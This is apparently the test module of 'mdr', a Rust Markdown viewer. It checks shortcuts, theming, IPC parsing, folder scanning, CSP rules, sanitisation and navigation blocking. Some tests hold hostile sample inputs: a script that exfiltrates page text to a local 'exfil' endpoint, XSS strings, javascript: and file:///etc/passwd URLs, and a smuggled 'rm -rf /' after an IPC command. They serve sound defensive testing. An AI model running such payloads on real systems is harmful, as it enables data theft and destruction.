        // JavaScript cannot close a wry window on its own; it must go through IPC.
        assert!(
            script.contains("ipc.postMessage") && script.contains(IPC_QUIT),
            "quit must post the {IPC_QUIT:?} IPC message, got: {script}"
        );
    }

    #[test]
    fn help_overlay_documents_every_shortcut() {
        let help = build_shortcuts_help_html();
        for sc in SHORTCUTS {
            assert!(
                help.contains(sc.description),
                "help overlay is missing the description of {:?}",
                sc.action
            );
        }
    }

    #[test]
    fn shortcut_labels_reach_the_overlay_and_are_not_empty() {
        // Renamed from a promise it did not keep: it asserted nothing about
        // escaping. That belongs to `escape_html`, tested below on its own.
        let help = build_shortcuts_help_html();
        assert!(
            !help.contains("<kbd></kbd>"),
            "shortcut labels must not render empty, got: {help}"
        );
        for sc in SHORTCUTS {
            assert!(
                help.contains(&escape_html(sc.label)),
                "{:?} is missing from the overlay",
                sc.label
            );
        }
    }

    #[test]
    fn escape_html_neutralises_the_characters_that_would_break_the_markup() {
        // The overlay interpolates labels and descriptions into HTML, so the
        // characters that close a tag or open an entity have to come out inert.
        assert_eq!(escape_html("a < b & c > d"), "a &lt; b &amp; c &gt; d");
        // Quotes are deliberately left alone: labels land in element *text*
        // (`<kbd>…</kbd>`, `<td>…</td>`), never in an attribute value, and text
        // content does not end at a quote. What matters is that the tag cannot
        // be closed early.
        assert_eq!(
            escape_html(r#"<img src=x onerror="alert(1)">"#),
            r#"&lt;img src=x onerror="alert(1)"&gt;"#
        );
        assert_eq!(escape_html("nothing to do"), "nothing to do");
        assert_eq!(
            escape_html("&amp;"),
            "&amp;amp;",
            "an ampersand is escaped once, not interpreted"
        );
    }

    #[test]
    fn build_html_wires_up_the_keyboard_layer() {
        let html = build_html("<p>Hello</p>", &[]);
        assert!(
            html.contains("window.mdrActions"),
            "generated page must include the keyboard action table"
        );
        assert!(
            html.contains("shortcuts-overlay"),
            "generated page must include the shortcuts help overlay"
        );
    }

    // --- theme toggle ---

    /// The opening `<html ...>` tag of a page, and nothing else.
    ///
    /// Searching the whole document for `data-theme` would pass on any page:
    /// the stylesheet carries `html[data-theme="dark"]` selectors whatever the
    /// setting. Only the tag says which scheme the page opens in.
    fn html_tag(page: &str) -> &str {
        let start = page
            .find("<html")
            .expect("a page should have an <html> tag");
        let end = page[start..].find('>').expect("unterminated <html> tag") + start;
        &page[start..=end]
    }

    #[test]
    fn a_code_block_gets_a_copy_button() {
        // `gui` has had one on every code block; `web` had none.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        assert!(
            page.contains("addCopyButtons"),
            "the buttons should be built"
        );
        assert!(page.contains(".copy-btn"), "the button needs its style");
        assert!(
            page.contains("clipboard") && page.contains("execCommand"),
            "a webview without the async clipboard still needs a way to copy"
        );
    }

    #[test]
    fn the_copy_button_label_is_not_searchable_text() {
        // The button is inside `.content` so it can sit over its code block,
        // and the search walker took every text node under `.content` — so
        // searching for "Copy" found one match per code block and could put a
        // highlight on a control.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        let walker = page
            .split_once("createTreeWalker")
            .expect("the search walker should be on the page")
            .1;
        let call = &walker[..walker.find(");").unwrap_or(walker.len())];
        assert!(
            !call.contains("NodeFilter.SHOW_TEXT, null"),
            "an unfiltered walker indexes the button label: {call}"
        );
        assert!(
            call.contains("closest('.copy-btn')") && call.contains("FILTER_REJECT"),
            "nodes under the copy button must be rejected: {call}"
        );
    }

    #[test]
    fn the_copy_button_only_claims_success_when_it_copied() {
        // Checking that the words are on the page says nothing about what
        // happens: the first version called `done()` inside a `try` and so
        // said "Copied" whenever `execCommand` returned false, which is how it
        // reports a refusal.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        let script = page
            .split_once("var copy = e.target.closest('.copy-btn')")
            .expect("the copy handler should be on the page")
            .1;
        let handler = &script[..script.find("\n    }});").unwrap_or(script.len())];

        // Each of the three ways this can end reaches its own outcome.
        assert!(
            handler.contains("if (document.execCommand('copy')) { done(); } else { failed(); }"),
            "a refusal must not be reported as a success: {handler}"
        );
        assert!(
            handler.contains("catch (err) {\n              failed();"),
            "an exception must say so too: {handler}"
        );
        assert!(
            handler.contains("writeText(text).then(done, fallback)"),
            "a rejected promise must reach the same failure: {handler}"
        );
        // And the textarea goes, however the attempt ended.
        assert!(
            handler.contains("finally {\n              // Even after an exception")
                && handler.contains("removeChild(area)"),
            "the textarea must be removed even after an exception: {handler}"
        );
    }

    #[test]
    fn a_reload_puts_the_copy_buttons_back() {
        // The swap replaces `.content`, which throws the buttons away with it.
        let dir = tempfile::tempdir().unwrap();
        let js = replace_active_tab_script(&tab_payload(
            "```sh\ncargo build\n```\n",
            dir.path(),
            None,
            None,
        ));
        assert!(
            js.contains("addCopyButtons"),
            "live reload should restore them: {js}"
        );
    }

    #[test]
    fn a_forced_theme_reaches_the_page_itself() {
        // `--theme light` used to stop at the terminal backend: the flag was
        // accepted, and the window still followed the system scheme.
        for (setting, expected) in [
            (crate::core::Theme::Dark, "dark"),
            (crate::core::Theme::Light, "light"),
        ] {
            let page = build_html_with_theme("<p>hi</p>", &[], setting);
            assert_eq!(
                html_tag(&page),
                format!(r#"<html data-theme="{expected}">"#),
                "{setting:?} should open the page in that scheme"
            );
        }
    }

    #[test]
    fn auto_leaves_the_page_to_the_system_scheme() {
        // No attribute, so the `prefers-color-scheme` rules decide — which is
        // what a reader who passed no flag gets, and what `t` then toggles
        // away from.
        let page = build_html_with_theme("<p>hi</p>", &[], crate::core::Theme::Auto);
        assert_eq!(html_tag(&page), "<html>");
    }

    #[test]
    fn a_forced_theme_also_settles_the_code_colours() {
        // The page palette and the syntax highlighting are two stylesheets. A
        // forced scheme has to reach both, or code blocks keep the system's.
        let page = build_html_with_theme(
            "<pre><code>fn main() {}</code></pre>",
            &[],
            crate::core::Theme::Light,
        );
        assert_eq!(html_tag(&page), r#"<html data-theme="light">"#);
        // Not `contains("hljs")`, and not the generic `html[data-theme=...]`
        // either: the first only says the library is on the page and the second
        // comes from the document stylesheet. What has to be there is a
        // highlighting rule scoped to the theme — drop
        // `theme_override_css(HIGHLIGHT_CSS)` and only this assertion notices.
        let scoped_highlighting = page
            .lines()
            .flat_map(|line| line.split('}'))
            .any(|rule| rule.contains(r#"html[data-theme="light"]"#) && rule.contains(".hljs"));
        assert!(
            scoped_highlighting,
            "no .hljs rule is scoped to the light theme, so code keeps the system colours"
        );
    }

    #[test]
    fn a_mermaid_page_initialises_on_the_page_theme_not_the_system_one() {
        // Mermaid used to read `prefers-color-scheme` directly, so with
        // `--theme light` on a dark desktop the page came out light and the
        // diagrams dark. It now reads the attribute first and only falls back
        // to the media query when there is none.
        //
        // This covers initialisation only. A diagram already drawn is not
        // recoloured by `t`, and neither is a native SVG produced by
        // `core::mermaid`, which carries its own colours.
        let page = build_html_with_theme(
            r#"<div class="mermaid">graph TD; A-->B;</div>"#,
            &[],
            crate::core::Theme::Light,
        );
        // The bundled library mentions `mermaid.initialize` itself, so it is the
        // last occurrence — mdr's own call, emitted after the bundle — that is
        // the one under test.
        let init = page
            .rfind("mermaid.initialize")
            .map(|i| &page[i..(i + 300).min(page.len())])
            .expect("a mermaid page should initialise it");
        assert!(
            init.contains("data-theme"),
            "mermaid should read the page theme first, got: {init}"
        );
        assert!(
            init.find("data-theme") < init.find("matchMedia"),
            "the page theme has to be consulted before the system one: {init}"
        );
    }

    #[test]
    fn the_real_stylesheet_yields_an_override_for_both_themes() {
        // The tests around this one feed it hand-written CSS. This one feeds it
        // what the page actually gets, so a change to how the stylesheet is
        // generated cannot silently stop the toggle from finding a theme.
        let out = theme_override_css(&crate::core::markdown::github_css());
        for theme in ["dark", "light"] {
            let marker = format!("[data-theme=\"{theme}\"]");
            assert!(
                out.contains(&marker),
                "no rules scoped to the {theme} theme in:\n{out}"
            );
            let scoped: Vec<&str> = out.lines().filter(|l| l.contains(&marker)).collect();
            assert!(
                scoped.iter().any(|l| l.contains("--bg")),
                "the {theme} override should carry the palette, got: {scoped:?}"
            );
        }
    }

    #[test]
    fn theme_override_css_scopes_dark_rules_under_a_data_attribute() {
        let css = "@media (prefers-color-scheme: dark) { .foo { color: red; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="dark"] .foo"#),
            "dark media rules must be re-emitted under the dark data-theme, got: {out}"
        );
        assert!(
            !out.contains("@media"),
            "overrides must not stay behind a media query, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_replaces_the_root_selector_instead_of_nesting_it() {
        let css = "@media (prefers-color-scheme: light) { :root { --bg: #fff; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="light"] { --bg: #fff; }"#),
            ":root must become the themed root itself, got: {out}"
        );
        assert!(
            !out.contains(":root"),
            ":root must not survive in the override, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_handles_comma_separated_selectors() {
        let css = "@media (prefers-color-scheme: dark) { .a, .b { color: red; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="dark"] .a,html[data-theme="dark"] .b"#),
            "every selector in a list must be scoped, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_ignores_non_theme_media_queries() {
        let css = "@media print { .a { color: red; } } @media (prefers-color-scheme: dark) { .b { color: blue; } }";
        let out = theme_override_css(css);
        assert!(
            !out.contains(".a"),
            "unrelated media queries must be left alone, got: {out}"
        );
        assert!(
            out.contains(".b"),
            "theme rules must be picked up, got: {out}"
        );
    }

    #[test]
    fn theme_toggle_overrides_cover_both_the_page_and_the_code_theme() {
        let html = build_html("<p><pre><code>x</code></pre></p>", &[]);
        assert!(
            html.contains(r#"html[data-theme="dark"]"#)
                && html.contains(r#"html[data-theme="light"]"#),
            "both themes must be available as explicit overrides"
        );
    }

    // --- IPC ---

    #[test]
    fn quit_request_is_recognised() {
        assert!(is_quit_request(IPC_QUIT));
    }

    // --- folders and the file list ---

    #[test]
    fn a_folder_is_scanned_for_markdown_and_skips_noise() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("README.md"), "# Index\n").unwrap();
        std::fs::create_dir_all(dir.path().join("docs")).unwrap();
        std::fs::write(dir.path().join("docs/a.md"), "# A\n").unwrap();
        std::fs::write(dir.path().join("notes.txt"), "not markdown").unwrap();
        std::fs::write(dir.path().join(".hidden.md"), "# no\n").unwrap();
        std::fs::create_dir_all(dir.path().join("target")).unwrap();
        std::fs::write(dir.path().join("target/no.md"), "# no\n").unwrap();

        let folder = FolderContext::from_root(dir.path(), true, true);
        let rels: Vec<&str> = folder.files.iter().map(|file| file.rel.as_str()).collect();
        assert_eq!(rels, ["docs/a.md", "README.md"]);
        assert_eq!(
            folder.first_markdown().and_then(Path::file_name),
            Some(std::ffi::OsStr::new("README.md"))
        );
        assert_eq!(folder.default_view(), "files");
    }

    #[test]
    fn a_file_gets_its_siblings_without_recursing() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("one.md"), "# One\n").unwrap();
        std::fs::write(dir.path().join("two.markdown"), "# Two\n").unwrap();
        std::fs::create_dir(dir.path().join("nested")).unwrap();
        std::fs::write(dir.path().join("nested/three.md"), "# Three\n").unwrap();

        let folder = FolderContext::for_file(&dir.path().join("one.md"));
        let rels: Vec<&str> = folder.files.iter().map(|file| file.rel.as_str()).collect();
        assert_eq!(rels, ["one.md", "two.markdown"]);
        assert_eq!(folder.default_view(), "outline");
    }

    #[test]
    fn a_directory_argument_opens_its_first_markdown_file() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("b.md"), "# B\n").unwrap();
        std::fs::write(dir.path().join("README.md"), "# Read me\n").unwrap();
        let (file, folder) = resolve_initial_document(dir.path()).unwrap();
        assert_eq!(file.file_name().unwrap(), "README.md");
        assert!(folder.is_some());
    }

    #[test]
    fn ipc_commands_carry_paths_through_json() {
        assert_eq!(parse_ipc_command(IPC_QUIT), Some(IpcCommand::Quit));
        assert_eq!(
            parse_ipc_command(IPC_OPEN_FOLDER),
            Some(IpcCommand::OpenFolder)
        );
        let message = serde_json::json!({
            "cmd": "open-file",
            "path": "/tmp/文档 with space.md",
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&message),
            Some(IpcCommand::OpenFile(PathBuf::from(
                "/tmp/文档 with space.md"
            )))
        );
        let new_tab = serde_json::json!({
            "cmd": "open-file-tab",
            "path": "/tmp/second.md",
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&new_tab),
            Some(IpcCommand::OpenFileNewTab(PathBuf::from("/tmp/second.md")))
        );
        let columns = serde_json::json!({
            "cmd": "open-file-columns",
            "path": "/tmp/third.md",
            "cols": 3,
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&columns),
            Some(IpcCommand::OpenFileColumns(
                PathBuf::from("/tmp/third.md"),
                3
            ))
        );
        // A page cannot ask for more than the three layouts mdr implements.
        let too_many = serde_json::json!({
            "cmd": "open-file-columns",
            "path": "/tmp/third.md",
            "cols": 9,
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&too_many),
            Some(IpcCommand::OpenFileColumns(
                PathBuf::from("/tmp/third.md"),
                3
            ))
        );
        let activate = serde_json::json!({
            "cmd": "activate-tab",
            "path": "/tmp/first.md",
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&activate),
            Some(IpcCommand::ActivateTab(PathBuf::from("/tmp/first.md")))
        );
        let close = serde_json::json!({
            "cmd": "close-tab",
            "path": "/tmp/first.md",
        })
        .to_string();
        assert_eq!(
            parse_ipc_command(&close),
            Some(IpcCommand::CloseTab(PathBuf::from("/tmp/first.md")))
        );
        assert_eq!(parse_ipc_command("{\"cmd\":\"open-file\"}"), None);
        assert_eq!(
            parse_ipc_command("{\"cmd\":\"open-file\",\"path\":\"\"}"),
            None
        );
        assert_eq!(parse_ipc_command("nonsense"), None);
    }

    #[test]
    fn folder_metadata_reaches_the_page_and_the_file_tab() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("one.md"), "# One\n").unwrap();
        std::fs::write(dir.path().join("two.md"), "# Two\n").unwrap();
        let folder = FolderContext::from_root(dir.path(), true, true);
        let path = folder.first_markdown().map(Path::to_path_buf).unwrap();
        let page = build_page_for(
            "<h1>One</h1><p>text</p>",
            &[],
            crate::core::Theme::Auto,
            false,
            Some(&path),
            true,
            Some(&folder),
        );
        assert!(page.contains("sidebar-tabs"), "{page}");
        assert!(page.contains(r#"id="tabbar""#), "{page}");
        assert!(page.contains(r#""filePath""#), "{page}");
        assert!(page.contains(r#""defaultView":"files""#), "{page}");
        assert!(page.contains(r#""rel":"one.md""#), "{page}");
        assert!(page.contains(r#""rel":"two.md""#), "{page}");
    }

    #[test]
    fn an_exported_page_has_no_tab_strip() {
        // Export is one self-contained file: there is no second document to
        // switch to, and no IPC channel to open one.
        let page = build_html("<p>hi</p>", &[]);
        assert!(!page.contains(r#"id="tabbar""#), "{page}");
        assert!(!page.contains(r#"<nav class="tabbar""#), "{page}");
    }

    #[test]
    fn the_window_csp_allows_direct_remote_images() {
        let body = r#"<p><img src="https://example.com/a.png" alt="a"></p>"#;
        let page = build_page_for(body, &[], crate::core::Theme::Auto, false, None, true, None);
        assert!(page.contains("img-src data: https: http:"), "{page}");
        assert!(
            page.contains(r#"src="https://example.com/a.png""#),
            "{page}"
        );
    }

    #[test]
    fn export_keeps_the_data_only_image_csp() {
        let page = build_html("<p>hi</p>", &[]);
        assert!(page.contains("img-src data:;"), "{page}");
        assert!(!page.contains("img-src data: https:"), "{page}");
    }

    #[test]
    fn a_likely_image_link_becomes_an_async_image() {
        let html = r#"<p><a href="https://images.example.com/a.png">shot</a></p>"#;
        let out = expand_remote_image_links_async(html);
        assert!(
            out.contains(r#"src="https://images.example.com/a.png""#),
            "{out}"
        );
        assert!(
            out.contains(r#"data-fallback-href="https://images.example.com/a.png""#),
            "{out}"
        );
        assert!(out.contains("loading=\"lazy\""), "{out}");
        assert!(!out.contains("data:image"), "{out}");
    }

    #[test]
    fn async_remote_images_keep_their_url_and_local_images_are_inlined() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("dot.png"),
            [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A],
        )
        .unwrap();
        let html = r#"<img src="https://example.com/a.png"><img src="dot.png">"#;
        let out = resolve_local_images_async(html, dir.path());
        assert!(out.contains(r#"src="https://example.com/a.png""#), "{out}");
        assert!(out.contains("loading=\"lazy\""), "{out}");
        assert!(out.contains("data:image/png;base64,"), "{out}");
    }

    // --- remote links that point at images ---

    #[test]
    fn linked_image_urls_are_told_apart_from_page_links() {
        assert!(looks_like_image_link(
            "https://images.unsplash.com/photo-1?w=800",
            "a photo"
        ));
        assert!(looks_like_image_link(
            "https://www.google.com/s2/favicons?domain=https://github.com&sz=32",
            "image"
        ));
        assert!(looks_like_image_link(
            "https://example.com/diagram.png",
            "open"
        ));
        assert!(!looks_like_image_link("https://dev.to/article", "dev.to"));
        assert!(!looks_like_image_link("https://example.com/about", "about"));
    }

    #[test]
    fn offline_keeps_a_linked_image_as_a_link() {
        crate::core::set_offline(true);
        let html = r#"<p><a href="https://images.example.com/shot.png">shot</a></p>"#;
        let out = expand_remote_image_links(html);
        crate::core::set_offline(false);
        assert!(out.contains("<a href="), "{out}");
        assert!(!out.contains("<img"), "{out}");
    }

    #[test]
    fn a_standalone_page_link_is_never_turned_into_an_image_tag() {
        let html = r#"<p><a href="https://dev.to/article">an article</a></p>"#;
        let out = expand_remote_image_links(html);
        assert_eq!(out, html);
    }

    // --- document sanitisation (#62) ---

    #[test]
    fn the_exfiltration_payload_does_not_survive_the_pipeline() {
        // The exact document from the report: a raw <script> in the Markdown
        // that navigates the window to an attacker-controlled host.
        let markdown = concat!(
            "# Notes\n\n",
            "<script>location.href=\"http://127.0.0.1:8765/exfil?d=\"",
            "+encodeURIComponent(document.body.innerText.slice(0,40));</script>\n",
        );
        let body = sanitize_document_html(&parse_markdown(markdown));
        let page = build_html(&body, &[]);

        assert!(!body.contains("127.0.0.1:8765"), "{body}");
        assert!(!body.contains("location.href"), "{body}");
        assert!(!page.contains("127.0.0.1:8765"), "payload reached the page");
        assert!(!page.contains("encodeURIComponent(document.body"), "{page}");
        assert!(
            page.contains("Notes"),
            "the document itself must still render"
        );
    }

    #[test]
    fn build_html_sanitises_the_body_on_its_own() {
        // Even a caller that forgets to sanitise cannot inject a script.
        let page = build_html(r"<p>hi</p><script>alert(1)</script>", &[]);
        assert!(!page.contains("alert(1)"), "{page}");
        assert!(page.contains("<p>hi</p>"));
    }

    #[test]
    fn build_html_keeps_the_scripts_of_mdr_itself() {
        // The sanitiser runs on the document only: mdr's own inline scripts
        // must be untouched, or the page loses search, shortcuts and zoom.
        let page = build_html("<p>hi</p><pre><code>x</code></pre>", &[]);
        assert!(page.contains("window.mdrActions"), "keyboard layer missing");
        assert!(page.contains("window.searchNav"), "search layer missing");
        assert!(
            page.contains("hljs.highlightAll();"),
            "highlighting missing"
        );
        assert!(page.contains("expand-overlay"), "image zoom missing");
    }

    #[test]
    fn build_html_hardens_the_csp() {
        let page = build_html("<p>hi</p>", &[]);
        for directive in [
            "default-src 'none'",
            "object-src 'none'",
            "frame-src 'none'",
            "form-action 'none'",
            "base-uri 'none'",
            "connect-src 'none'",
            // Local images are inlined, so this one has to stay.
            "img-src data:",
        ] {
            assert!(page.contains(directive), "CSP misses {directive}: {page}");
        }
    }

    #[test]
    fn allow_connect_only_opens_connect_src_to_self() {
        let theme = crate::core::Theme::Auto;
        let closed = build_page("<p>hi</p>", &[], theme, false);
        let open = build_page("<p>hi</p>", &[], theme, true);
        assert!(closed.contains("connect-src 'none'"));
        assert!(open.contains("connect-src 'self'"));
        // Nothing but that one directive differs.
        assert_eq!(
            open.replace("connect-src 'self'", "connect-src 'none'"),
            closed
        );
    }

    #[test]
    fn a_mermaid_diagram_still_reaches_the_page() {
        let md = "```mermaid\ngraph LR\n  A-->B\n```";
        let page = build_html(&parse_markdown(md), &[]);
        assert!(
            page.contains("mermaid-diagram")
                || page.contains("mermaid-error")
                || page.contains("mermaid-fallback")
                || page.contains(r#"class="mermaid""#),
            "sanitisation must not eat the Mermaid output"
        );
    }

    #[test]
    fn the_live_reload_script_carries_sanitised_html() {
        let dir = std::env::temp_dir();
        let js = replace_active_tab_script(&tab_payload(
            "<script>alert(1)</script>\n\n# Title\n",
            &dir,
            None,
            None,
        ));
        assert!(!js.contains("alert(1)"), "{js}");
        assert!(js.contains("Title"), "{js}");
        assert!(js.contains("mdrTabs.replaceActive"), "{js}");
        assert!(js.contains(".content"), "the fallback keeps working: {js}");
    }

    #[test]
    fn a_new_tab_script_carries_the_layout_and_a_path() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("doc.md");
        std::fs::write(&path, "# Hello\n").unwrap();
        let payload = tab_payload("# Hello\n", dir.path(), Some(&path), None);
        let js = add_tab_script(&payload, 3, true);
        assert!(js.contains("mdrTabs.add"), "{js}");
        assert!(js.contains(r#""columns":3"#), "{js}");
        assert!(js.contains(r#""activate":true"#), "{js}");
        assert!(js.contains("Hello"), "{js}");
        assert!(js.contains("filePath"), "{js}");
    }

    #[test]
    fn an_update_goes_to_the_tab_that_owns_the_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("doc.md");
        std::fs::write(&path, "# Hello\n").unwrap();
        let payload = tab_payload("# Hello\n", dir.path(), Some(&path), None);
        let js = update_tab_script(&payload);
        assert!(js.contains("mdrTabs.update"), "{js}");
        assert!(js.contains("doc.md"), "{js}");
    }

    #[test]
    fn a_column_switch_names_the_tab_and_the_layout() {
        let path = PathBuf::from("/tmp/双栏 文档.md");
        let js = set_tab_columns_script(&path, 2);
        assert!(js.contains("setColumns"), "{js}");
        assert!(js.contains("双栏 文档.md"), "{js}");
        assert!(js.contains(",2)"), "{js}");
    }

    #[test]
    fn the_anchor_script_escapes_its_argument() {
        // The anchor comes from the document, so it has to be escaped, not
        // concatenated: the quote must come out backslashed.
        let js = scroll_to_anchor_script("a\");alert(1);//");
        assert!(js.contains(r#"getElementById("a\");alert(1);//")"#), "{js}");
    }

    #[test]
    fn percent_encoded_utf8_paths_keep_their_unicode_characters() {
        for (encoded, expected) in [
            ("caf%C3%A9.md", "café.md"),
            ("%E6%97%A5%E6%9C%AC.md", "日本.md"),
            ("%F0%9F%93%9D.md", "📝.md"),
            ("café%20notes.md", "café notes.md"),
            ("caf%c3%a9.md", "café.md"),
        ] {
            assert_eq!(percent_decode(encoded), expected, "{encoded}");
        }
    }

    #[test]
    fn percent_encoded_paths_handle_literal_and_invalid_escapes() {
        for (encoded, expected) in [
            ("", ""),
            ("plain+name.md", "plain+name.md"),
            ("a%20b.md", "a b.md"),
            ("%2520.md", "%20.md"),
            ("%", "%"),
            ("%A", "%A"),
            ("%ZZ.md", "%ZZ.md"),
            ("%aé.md", "%aé.md"),
            ("%FF.md", "�.md"),
        ] {
            assert_eq!(percent_decode(encoded), expected, "{encoded}");
        }
    }

    #[test]
    fn percent_encoded_unicode_image_names_are_resolved() {
        let dir = tempfile::tempdir().unwrap();
        let image_path = dir.path().join("café.png");
        image::RgbaImage::new(1, 1).save(&image_path).unwrap();
        let html = r#"<img src="caf%C3%A9.png" alt="coffee">"#;
        let resolved = resolve_local_images(html, dir.path());
        assert!(resolved.contains("data:image/png;base64,"), "{resolved}");
        assert!(!resolved.contains("caf%C3%A9.png"), "{resolved}");

        // Decoding must not bypass the existing image containment boundary.
        let docs = dir.path().join("docs");
        std::fs::create_dir(&docs).unwrap();
        let outside = r#"<img src="%2E%2E/caf%C3%A9.png" alt="outside">"#;
        assert_eq!(resolve_local_images(outside, &docs), outside);
    }

    #[test]
    fn percent_encoded_unicode_markdown_links_name_the_real_file() {
        let dir = tempfile::tempdir().unwrap();
        let current = dir.path().join("index.md");
        let linked = dir.path().join("café.md");
        std::fs::write(&linked, "# Café").unwrap();
        let absolute = format!("file://{}/caf%C3%A9.md", dir.path().display());
        for url in ["caf%C3%A9.md", absolute.as_str()] {
            let decision = navigation_decision(url, &current);
            assert_eq!(decision, NavDecision::OpenDocument(linked.clone()));
            let NavDecision::OpenDocument(path) = decision else {
                unreachable!();
            };
            assert_eq!(std::fs::read_to_string(path).unwrap(), "# Café");
        }
    }

    // --- navigation (#55) ---

    #[test]
    fn the_initial_document_is_allowed_to_load() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(navigation_decision("about:blank", doc), NavDecision::Allow);
        assert_eq!(navigation_decision("", doc), NavDecision::Allow);
    }

    #[test]
    fn only_the_engines_own_html_load_counts_as_the_page() {
        // WebView2 loads `with_html`/`load_html` as this base64 data URL; the
        // window is blank without recognising it.
        assert!(is_engine_page_load(
            "data:text/html;charset=utf-8;base64,PCFET0NUWVBFIGh0bWw+"
        ));
        // Anything a document could navigate to on its own stays out.
        assert!(!is_engine_page_load("data:text/html,<h1>hi</h1>"));
        assert!(!is_engine_page_load("https://example.com/"));
        assert!(!is_engine_page_load("about:blank"));
    }

    #[test]
    fn http_links_go_to_the_system_browser() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("https://example.com/a", doc),
            NavDecision::OpenExternally("https://example.com/a".to_string())
        );
        assert_eq!(
            navigation_decision("http://example.com/a?b=1#c", doc),
            NavDecision::OpenExternally("http://example.com/a?b=1#c".to_string())
        );
        assert_eq!(
            navigation_decision("mailto:someone@example.com", doc),
            NavDecision::OpenExternally("mailto:someone@example.com".to_string())
        );
    }

    #[test]
    fn anchors_scroll_instead_of_navigating() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("#section-1", doc),
            NavDecision::Anchor("section-1".to_string())
        );
        // WebKit resolves the link against the about:blank base URL first.
        assert_eq!(
            navigation_decision("about:blank#section-1", doc),
            NavDecision::Anchor("section-1".to_string())
        );
    }

    #[test]
    fn a_local_markdown_file_is_opened_in_the_window() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("file:///docs/other.md", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/other.md"))
        );
        assert_eq!(
            navigation_decision("file:///docs/a%20b.markdown", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/a b.markdown"))
        );
        // Relative links, should the engine hand one over unresolved.
        assert_eq!(
            navigation_decision("other.md", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/other.md"))
        );
    }

    #[test]
    fn everything_else_is_refused() {
        let doc = Path::new("/docs/page.md");
        for url in [
            "file:///etc/passwd",
            "file:///docs/report.pdf",
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:msgbox(1)",
            "ftp://example.com/x",
            "chrome://settings",
        ] {
            assert_eq!(
                navigation_decision(url, doc),
                NavDecision::Block,
                "{url} must be refused"
            );
        }
    }

    #[test]
    fn scheme_detection_does_not_trip_on_paths() {
        assert!(has_scheme("https://example.com"));
        assert!(has_scheme("javascript:alert(1)"));
        assert!(!has_scheme("notes/a:b.md"));
        assert!(!has_scheme("./other.md"));
        assert!(!has_scheme("other.md"));
    }

    #[test]
    fn unknown_ipc_messages_do_not_close_the_window() {
        // The page renders untrusted Markdown; a stray postMessage must not
        // be able to make anything but an exact quit request happen.
        for message in ["", "quit", "mdr:quit\n", " mdr:quit", "mdr:quit; rm -rf /"] {
            assert!(
                !is_quit_request(message),
                "{message:?} must not be treated as a quit request"
            );
        }
    }
}
